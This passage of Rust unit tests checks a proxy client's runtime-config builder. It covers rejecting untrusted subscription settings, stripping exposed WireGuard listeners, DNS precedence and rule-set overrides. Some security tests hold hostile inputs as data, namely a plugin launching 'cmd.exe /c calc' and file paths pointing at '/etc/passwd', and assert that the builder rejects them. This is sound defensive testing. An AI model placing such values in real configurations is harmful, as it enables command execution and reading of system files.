                    "method": "aes-128-gcm",
                    "password": "secret",
                    "plugin": { "command": "cmd.exe", "args": ["/c", "calc"] }
                }
            }
        ]);
        let err =
            build_runtime_config(&AppConfig::default(), &plugin_cfg, dir.path(), None).unwrap_err();
        assert!(err.message.contains("protocol.plugin"));

        // 3. Arbitrary rule_set file path outside data_dir/rule-artifacts rejected
        let mut rs_cfg = sample_proxy_config();
        rs_cfg.content.as_mut().unwrap()["route"]["rule_sets"] = json!([
            { "tag": "leak", "type": "file", "format": "zrs", "path": "/etc/passwd" }
        ]);
        let err =
            build_runtime_config(&AppConfig::default(), &rs_cfg, dir.path(), None).unwrap_err();
        assert!(err.message.contains("rule-artifacts"));

        // 4. Arbitrary geoip_database / asn_database outside data_dir rejected
        let mut db_cfg = sample_proxy_config();
        db_cfg.content.as_mut().unwrap()["route"]["asn_database"] = json!("/etc/passwd");
        let err =
            build_runtime_config(&AppConfig::default(), &db_cfg, dir.path(), None).unwrap_err();
        assert!(err.message.contains("asn_database"));

        // 5. Profile tailscale state_path outside data_dir/endpoint-state rejected
        let mut ts_cfg = sample_proxy_config();
        ts_cfg.content.as_mut().unwrap()["endpoints"] = json!([
            {
                "tag": "ts-evil",
                "protocol": { "type": "tailscale", "state_path": "/tmp/outside.json" }
            }
        ]);
        let err =
            build_runtime_config(&AppConfig::default(), &ts_cfg, dir.path(), None).unwrap_err();
        assert!(err.message.contains("endpoint-state"));
    }

    #[test]
    fn persisted_proxy_mode_survives_content_replacement_and_falls_back_when_global_target_removed()
    {
        let dir = tempfile::tempdir().unwrap();
        let mut cfg = sample_proxy_config();
        cfg.proxy_mode = Some(crate::models::proxy_config::ProxyModePreference {
            mode: crate::models::gui_core::GuiProxyMode::Global,
            global_outbound: Some("jp-1".to_string()),
        });
        let composed = build_runtime_config(&AppConfig::default(), &cfg, dir.path(), None)
            .unwrap()
            .kernel_config;
        assert_eq!(composed["mode"]["type"], "global");
        assert_eq!(composed["mode"]["outbound"], "jp-1");

        // Simulate subscription refresh where `jp-1` was removed from outbounds:
        // composition falls back cleanly to `rule` mode rather than breaking the profile.
        cfg.proxy_mode = Some(crate::models::proxy_config::ProxyModePreference {
            mode: crate::models::gui_core::GuiProxyMode::Global,
            global_outbound: Some("deleted-node".to_string()),
        });
        let fallback = build_runtime_config(&AppConfig::default(), &cfg, dir.path(), None)
            .unwrap()
            .kernel_config;
        assert_eq!(fallback["mode"]["type"], "rule");
    }

    #[test]
    fn untrusted_profile_endpoint_non_loopback_listeners_are_stripped_while_user_endpoints_stay_intact(
    ) {
        use base64::{engine::general_purpose::STANDARD, Engine as _};
        let dir = tempfile::tempdir().unwrap();
        let mut cfg = sample_proxy_config();
        cfg.content.as_mut().unwrap()["endpoints"] = json!([
            {
                "tag": "sub-wg-dual",
                "enabled": true,
                "listen": { "address": "0.0.0.0", "port": 51820 },
                "directions": { "inbound": true, "outbound": true },
                "protocol": {
                    "type": "wireguard",
                    "private_key": STANDARD.encode([1; 32]),
                    "addresses": ["10.9.0.2/32"],
                    "peers": [{
                        "public_key": STANDARD.encode([2; 32]),
                        "endpoint": "198.51.100.1:51820",
                        "allowed_ips": ["10.9.0.0/24"]
                    }]
                }
            },
            {
                "tag": "sub-wg-inbound-only",
                "enabled": true,
                "listen": { "address": "::", "port": 51821 },
                "directions": { "inbound": true, "outbound": false },
                "protocol": {
                    "type": "wireguard",
                    "private_key": STANDARD.encode([3; 32]),
                    "addresses": ["10.9.1.2/32"],
                    "peers": [{
                        "public_key": STANDARD.encode([4; 32]),
                        "allowed_ips": ["10.9.1.0/24"]
                    }]
                }
            },
            {
                "tag": "sub-wg-loopback",
                "enabled": true,
                "listen": { "address": "127.0.0.1", "port": 51822 },
                "directions": { "inbound": true, "outbound": true },
                "protocol": {
                    "type": "wireguard",
                    "private_key": STANDARD.encode([5; 32]),
                    "addresses": ["10.9.2.2/32"],
                    "peers": [{
                        "public_key": STANDARD.encode([6; 32]),
                        "endpoint": "198.51.100.2:51822",
                        "allowed_ips": ["10.9.2.0/24"]
                    }]
                }
            }
        ]);

        let mut app = AppConfig::default();
        app.user_endpoints = vec![json!({
            "tag": "user-wg-server",
            "enabled": true,
            "listen": { "address": "0.0.0.0", "port": 51830 },
            "directions": { "inbound": true, "outbound": true },
            "protocol": {
                "type": "wireguard",
                "private_key": STANDARD.encode([7; 32]),
                "addresses": ["10.10.0.1/32"],
                "peers": [{
                    "public_key": STANDARD.encode([8; 32]),
                    "endpoint": "198.51.100.3:51830",
                    "allowed_ips": ["10.10.0.0/24"]
                }]
            }
        })];

        let composed = build_runtime_config(&app, &cfg, dir.path(), None)
            .unwrap()
            .kernel_config;
        let endpoints = composed["endpoints"].as_array().unwrap();

        // Dual-direction subscription WG has non-loopback `listen` stripped & inbound disabled.
        let dual = endpoints
            .iter()
            .find(|e| e["tag"] == "sub-wg-dual")
            .unwrap();
        assert!(dual.get("listen").is_none());
        assert_eq!(dual["directions"]["inbound"], false);
        assert_eq!(dual["directions"]["outbound"], true);

        // Pure inbound-only non-loopback subscription WG is dropped entirely.
        assert!(endpoints.iter().all(|e| e["tag"] != "sub-wg-inbound-only"));

        // Loopback subscription WG listener is allowed.
        let loopback = endpoints
            .iter()
            .find(|e| e["tag"] == "sub-wg-loopback")
            .unwrap();
        assert_eq!(loopback["listen"]["address"], "127.0.0.1");
        assert_eq!(loopback["directions"]["inbound"], true);

        // User-authored WG endpoint retains its explicit 0.0.0.0:51830 listener.
        let user_ep = endpoints
            .iter()
            .find(|e| e["tag"] == "user-wg-server")
            .unwrap();
        assert_eq!(user_ep["listen"]["address"], "0.0.0.0");
        assert_eq!(user_ep["listen"]["port"], 51830);
        assert_eq!(user_ep["directions"]["inbound"], true);
    }

    #[test]
    fn build_runtime_config_is_deterministic_and_does_not_mutate_source() {
        let dir = tempfile::tempdir().unwrap();
        let app = AppConfig::default();
        let cfg = sample_proxy_config();
        let snapshot_before = serde_json::to_string(&cfg).unwrap();

        let bundle_1 = build_runtime_config(&app, &cfg, dir.path(), None).unwrap();
        let bundle_2 = build_runtime_config(&app, &cfg, dir.path(), None).unwrap();

        assert_eq!(bundle_1, bundle_2);
        assert_eq!(serde_json::to_string(&cfg).unwrap(), snapshot_before);
        assert_eq!(
            bundle_1
                .kernel_config
                .pointer("/outbound_groups/0/selected")
                .and_then(Value::as_str),
            Some("jp-1")
        );
        // Client DNS injected when proxy config doesn't define its own DNS.
        assert!(bundle_1
            .kernel_config
            .pointer("/runtime/dns/servers")
            .is_some());
        // Local mixed inbound auto-inserted using AppConfig.system_proxy.local_proxy.
        assert_eq!(
            bundle_1.system_proxy.port,
            app.system_proxy.local_proxy.port
        );
    }

    #[test]
    fn build_runtime_config_preserves_proxy_config_dns_and_resolves_rule_artifacts() {
        let dir = tempfile::tempdir().unwrap();
        let db = AppDatabase::open_in(dir.path()).unwrap();
        let zrs = rule_artifact::compile_rule_payload(
            b"payload:\n  - DOMAIN-SUFFIX,example.org\n",
            "clash-classical-yaml",
            "custom",
            true,
        )
        .unwrap();
        let meta = rule_artifact::store_verified_zrs(&db, dir.path(), &zrs).unwrap();

        let mut cfg = sample_proxy_config();
        cfg.content.as_mut().unwrap()["runtime"] = json!({
            "dns": {
                "servers": { "local": { "type": "udp", "host": "8.8.8.8", "port": 53 } },
                "default_server": "local",
                "dispatch": [],
                "answer": { "type": "real" }
            }
        });
        cfg.content.as_mut().unwrap()["route"]["rules"] = json!([
            {
                "condition": { "type": "rule_set", "tag": "custom" },
                "action": { "type": "route", "outbound": "Proxy" }
            }
        ]);
        cfg.rule_sets.push(ProxyRuleSet {
            tag: "custom".into(),
            name: "custom".into(),
            source: ProxyRuleSetSource::Remote {
                url: "https://example.invalid/custom.yaml".into(),
                format: "clash-classical-yaml".into(),
                update_interval_secs: None,
                user_agent: None,
            },
            read_only: true,
            etag: None,
            last_modified: None,
            raw_sha256: None,
            artifact_sha256: Some(meta.sha256.clone()),
            entry_count: Some(meta.entry_count),
            last_checked_at_unix_ms: None,
            last_updated_at_unix_ms: None,
            last_error: None,
        });

        let app = AppConfig::default();
        let bundle = build_runtime_config(&app, &cfg, dir.path(), None).unwrap();
        assert_eq!(
            bundle
                .kernel_config
                .pointer("/runtime/dns/default_server")
                .and_then(Value::as_str),
            Some("local")
        );
        let rs_path = bundle
            .kernel_config
            .pointer("/route/rule_sets/0/path")
            .and_then(Value::as_str)
            .unwrap();
        assert!(rs_path.ends_with(&format!("{}.zrs", meta.sha256)));
    }

    #[test]
    fn dns_precedence_matrix_and_hosts_preservation() {
        let dir = tempfile::tempdir().unwrap();
        let mut cfg = sample_proxy_config();
        cfg.content.as_mut().unwrap()["runtime"] = json!({
            "dns": {
                "servers": {
                    "alidns": { "type": "udp", "host": "223.5.5.5", "port": 53 }
                },
                "default_server": "alidns",
                "dispatch": [],
                "answer": { "type": "real" },
                "hosts": {
                    "sub.internal": ["10.0.0.10"],
                    "override.internal": ["10.0.0.20"]
                }
            }
        });

        // 1. Auto + client NOT customized (P3) -> P2 subscription DNS wins.
        let mut app = AppConfig::default();
        assert!(!app.dns_customized);
        let p2_bundle = build_runtime_config(&app, &cfg, dir.path(), None).unwrap();
        assert_eq!(
            p2_bundle
                .kernel_config
                .pointer("/runtime/dns/default_server")
                .and_then(Value::as_str),
            Some("alidns")
        );
        assert_eq!(
            p2_bundle
                .kernel_config
                .pointer("/runtime/dns/answer/type")
                .and_then(Value::as_str),
            Some("real")
        );

        // 2. Auto + client explicitly customized (P1) -> P1 client DNS (Cloudflare + Fake-IP + $route_final) wins
        //    AND profile `runtime.dns.hosts` is preserved under client manual hosts.
        app.dns_customized = true;
        app.hosts
            .entries
            .push(crate::models::hosts::ClientHostsEntry {
                id: "h1".into(),
                pattern: "override.internal".into(),
                addresses: vec!["10.9.9.9".into()],
                enabled: true,
                comment: None,
            });
        let p1_bundle = build_runtime_config(&app, &cfg, dir.path(), None).unwrap();
        assert_eq!(
            p1_bundle
                .kernel_config
                .pointer("/runtime/dns/default_server")
                .and_then(Value::as_str),
            Some("cloudflare")
        );
        assert_eq!(
            p1_bundle
                .kernel_config
                .pointer("/runtime/dns/answer/type")
                .and_then(Value::as_str),
            Some("fake_ip")
        );
        assert_eq!(
            p1_bundle
                .kernel_config
                .pointer("/runtime/dns/servers/cloudflare/detour")
                .and_then(Value::as_str),
            Some("Proxy")
        );
        assert_eq!(
            p1_bundle
                .kernel_config
                .pointer("/runtime/dns/hosts/sub.internal"),
            Some(&json!(["10.0.0.10"]))
        );
        assert_eq!(
            p1_bundle
                .kernel_config
                .pointer("/runtime/dns/hosts/override.internal"),
            Some(&json!(["10.9.9.9"]))
        );

        // 3. Explicit per-profile `use-profile` overrides P1 client DNS.
        cfg.dns_preference = crate::models::proxy_config::ProxyDnsPreference::UseProfile;
        let forced_profile = build_runtime_config(&app, &cfg, dir.path(), None).unwrap();
        assert_eq!(
            forced_profile
                .kernel_config
                .pointer("/runtime/dns/default_server")
                .and_then(Value::as_str),
            Some("alidns")
        );

        // 4. Explicit per-profile `use-client` forces client DNS even when `dns_customized == false`.
        app.dns_customized = false;
        cfg.dns_preference = crate::models::proxy_config::ProxyDnsPreference::UseClient;
        let forced_client = build_runtime_config(&app, &cfg, dir.path(), None).unwrap();
        assert_eq!(
            forced_client
                .kernel_config
                .pointer("/runtime/dns/default_server")
                .and_then(Value::as_str),
            Some("cloudflare")
        );
    }

    #[test]
    fn local_proxy_port_and_user_rule_set_take_precedence_over_subscription() {
        let dir = tempfile::tempdir().unwrap();
        let db = AppDatabase::open_in(dir.path()).unwrap();
        let sub_zrs = rule_artifact::compile_rule_payload(
            b"payload:\n  - DOMAIN-SUFFIX,sub.example\n",
            "clash-classical-yaml",
            "shared-rs",
            true,
        )
        .unwrap();
        let sub_meta = rule_artifact::store_verified_zrs(&db, dir.path(), &sub_zrs).unwrap();
        let user_zrs = rule_artifact::compile_rule_payload(
            b"payload:\n  - DOMAIN-SUFFIX,user.example\n",
            "clash-classical-yaml",
            "shared-rs",
            true,
        )
        .unwrap();
        let user_meta = rule_artifact::store_verified_zrs(&db, dir.path(), &user_zrs).unwrap();

        let mut cfg = sample_proxy_config();
        cfg.content.as_mut().unwrap()["inbounds"] = json!([
            {
                "tag": "sub-mixed",
                "listen": { "address": "127.0.0.1", "port": 10808 },
                "protocol": { "type": "mixed" }
            }
        ]);
        cfg.rule_sets.push(ProxyRuleSet {
            tag: "shared-rs".into(),
            name: "Sub Shared".into(),
            source: ProxyRuleSetSource::Remote {
                url: "https://example.invalid/sub.yaml".into(),
                format: "clash-classical-yaml".into(),
                update_interval_secs: None,
                user_agent: None,
            },
            read_only: true,
            etag: None,
            last_modified: None,
            raw_sha256: None,
            artifact_sha256: Some(sub_meta.sha256.clone()),
            entry_count: Some(sub_meta.entry_count),
            last_checked_at_unix_ms: None,
            last_updated_at_unix_ms: None,
            last_error: None,
        });

        let mut app = AppConfig::default();
        app.system_proxy.local_proxy.host = "127.0.0.1".into();
        app.system_proxy.local_proxy.port = 17890;
        app.user_rule_sets.push(UserRuleSet {
            tag: "shared-rs".into(),
            name: "User Shared".into(),
            source: crate::models::rule_set::UserRuleSetSource::Local {
                rules_text: "DOMAIN-SUFFIX,user.example".into(),
            },
            etag: None,
            last_modified: None,
            raw_sha256: Some(user_meta.sha256.clone()),
            artifact_sha256: Some(user_meta.sha256.clone()),
            entry_count: Some(user_meta.entry_count),
            last_checked_at_unix_ms: None,
            last_updated_at_unix_ms: None,
            last_error: None,
        });

        let bundle = build_runtime_config(&app, &cfg, dir.path(), None).unwrap();
        assert_eq!(bundle.system_proxy.port, 17890);
        assert_eq!(
            bundle
                .kernel_config
                .pointer("/inbounds/0/listen/port")
                .and_then(Value::as_u64),
            Some(17890)
        );
        let rs_path = bundle
            .kernel_config
            .pointer("/route/rule_sets/0/path")
            .and_then(Value::as_str)
            .unwrap();
        assert!(
            rs_path.ends_with(&format!("{}.zrs", user_meta.sha256)),
            "expected client user_rule_sets artifact to override same-tag profile rule_set, got {rs_path}"
        );
    }
}
